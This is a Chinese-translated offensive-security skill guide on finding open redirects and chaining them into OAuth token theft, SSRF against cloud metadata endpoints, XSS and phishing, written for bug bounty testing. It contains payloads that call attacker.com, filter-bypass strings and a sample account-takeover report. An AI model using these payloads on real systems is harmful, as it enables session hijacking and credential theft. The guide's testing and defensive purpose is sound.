---
name: open-redirect-chaining-attacks
title: 开放重定向与链式攻击
description: 识别开放重定向漏洞 —— 应用基于未校验的输入将用户导向任意外部 URL。通过将开放重定向与 OAuth 令牌窃取、SSRF 或钓鱼进行串联，证明最大影响，把这一通常低危的发现升级为高危报告。
platforms: [all]
severity_hint: 按实际影响评估（原难度：beginner）
tags: [open-redirect, oauth, phishing, bug-hunting, exploit-chaining, url-redirection]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/open-redirect-chaining-attacks/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 开放重定向与链式攻击

## 使用场景
- 当遇到用于导航的 URL 参数时：`?next=`、`?returnUrl=`、`?redirect_to=`、`?url=`。
- 当测试登录门户、登出表单或在完成后重定向用户的多步结算流程时。
- 当 OAuth 集成将 `redirect_uri` 限制在目标域名，但该域名上存在可用来窃取令牌的开放重定向时。
- 用于借助可信的企业域名开展极具可信度的钓鱼活动。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别开放重定向

```text
# 概念：确认更改目标 URL 是否会强制返回 301/302 HTTP 响应
# 并指向攻击者控制的站点。

# 1. 探测明显的参数
https://target.com/login?next=https://attacker.com

# 2. 检查 HTTP 响应
HTTP/1.1 302 Found
Location: https://attacker.com
# 漏洞已确认！
```

### 阶段 2：绕过过滤器与校验

```text
# 概念：开发者常常试图校验 URL（例如确保其以有效域名或 `/` 开头）。
# 我们必须创造性地绕过这些检查。

# 1. 绕过"必须以 target.com 开头"的校验
https://target.com/login?next=https://target.com.attacker.com     # 攻击者创建巧妙的子域
https://target.com/login?next=https://attacker.com/target.com     # 将目标名称放入路径
https://target.com/login?next=https://target.com@attacker.com     # 利用基础认证结构

# 2. 双重 URL 编码与空白字符
https://target.com/login?next=%0d%0a//attacker.com                # CRLF 注入绕过
https://target.com/login?next=\/\/attacker.com                    # 反斜杠绕过
https://target.com/login?next=//attacker.com                      # 协议相对 URL（浏览器会解析为 http/https）

# 3. 尾部斜杠与浏览器规范化
https://target.com/login?next=https://attacker.com%2F%2E%2E%2F    # 浏览器对编码的解析与后端不同
```

### 阶段 3：利用与影响升级（对漏洞赏金至关重要）

```text
# 注意：许多漏洞赏金项目将基础开放重定向标记为"范围外"或"低危"，
# 因为其影响"只是"钓鱼。你必须进行串联！

# 升级 1：OAuth 令牌窃取（高/严重影响）
# 场景：目标使用 Google OAuth。`redirect_uri` 必须严格匹配 `https://target.com/callback`。
# 攻击者利用 target.com 上的开放重定向。
https://accounts.google.com/o/oauth2/auth?client_id=target_id&redirect_uri=https://target.com/callback?next=https://attacker.com&response_type=token

# 结果：Google 信任 target.com，将令牌发送给 target.com。target.com 执行开放重定向，
# 通过 Referer 头部或 URL 片段把 OAuth 令牌转发给 attacker.com。会话被夺取！

# 升级 2：绕过 SSRF 防御（高/严重影响）
# 场景：某 API 从用户提供的 URL 获取数据，但封禁 `http://169.254.169.254`（AWS 元数据）。
# 攻击者改为提供开放重定向 URL：
POST /api/fetch HTTP/1.1
{"url": "https://target.com/redirect?to=http://169.254.169.254/latest/meta-data/"}
# 结果：严格的 SSRF 过滤器放行了 `https://target.com`，但 HTTP 客户端跟随 302 重定向直接进入元数据服务，从而绕过过滤器。

# 升级 3：跨站脚本（XSS）（中危影响）
# 场景：重定向通过 JavaScript 的 `window.location = params.url` 处理，而非 HTTP 302。
https://target.com/redirect?to=javascript:alert(document.cookie)
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[向重定向参数注入 `https://attacker.com`] --> B{是否发生 302 重定向？}
    B -->|否| C[尝试过滤器绕过：`target.com@attacker.com`、`//`、`\/\/`]
    B -->|是| D{评估影响升级}
    D --> E[与 OAuth `redirect_uri` 串联]
    D --> F[与 SSRF 过滤器串联]
    D --> G[尝试 `javascript:` 实现 DOM/反射型 XSS]
```


## 🔵 蓝队检测与防御
- **严格白名单**：维护一份硬编码的可接受重定向目的地映射表，并传递索引而非 URL。
  - 安全：`?redirect_to=1`（映射到 `/dashboard`）
- **强制相对 URL**：校验重定向 URL 以单个 `/` 开头，且不以 `//` 或 `http` 开头，确保将用户严格限制在当前域名内。
- **确认页面**：如果确有必要重定向到外部，强制使用过渡页 "You are leaving Target.com, click here to continue"。这能完全消除 OAuth 令牌窃取与自动化 SSRF 串联。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 开放重定向（Open Redirect） | 一种输入校验缺陷，其中不可信数据指定了 Web 重定向的目标 |
| 漏洞利用链（Exploit Chaining） | 将多个低危漏洞组合以实现高危影响的过程 |
| OAuth 令牌窃取 | 利用已授权客户端域名上的开放重定向，从授权提供方窃取令牌 |

## 输出格式
```
漏洞赏金报告：通过 OAuth 与开放重定向链实现账户接管
===================================================================
漏洞：开放重定向升级为 OAuth 令牌窃取（账户接管）
严重程度：高（CVSS 8.1）
目标：GET /login/redirect?url=

描述：
在 `/login/redirect?url=` 处存在典型的开放重定向。虽然通常只是低危钓鱼向量，但该漏洞可与应用的 GitHub OAuth 流程串联。OAuth 配置正确地将回调限制为 `https://target.com/`，但通过将开放重定向嵌入 OAuth 回调流程，攻击者可以窃取 OAuth 授权码。

复现步骤：
1. 向受害者发送以下精心构造的 Microsoft OAuth 链接：
   `https://github.com/login/oauth/authorize?client_id=TARGET_ID&redirect_uri=https://target.com/login/redirect?url=https://attacker.com/log`
2. 用户在 GitHub 上授权该应用。
3. GitHub 将 code 发送到：`https://target.com/login/redirect?url=https://attacker.com/log&code=xyz123`
4. Target.com 执行开放重定向。
5. 受害者的浏览器在 HTTP Referer 头部中将 `code` 发送至 `attacker.com/log`。
6. 攻击者使用窃取的 `code` 授权自己的会话。

影响：
对任何使用 GitHub 单点登录的用户实现完全账户接管（ATO）。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[未校验的重定向与转发](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/04-Testing_for_Client-side_URL_Redirect)
- PortSwigger：[开放路由漏洞](https://portswigger.net/web-security/ssrf/knowledge-base#open-redirection)
- PayloadsAllTheThings：[开放重定向](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Open%20Redirect)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/open-redirect-chaining-attacks/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
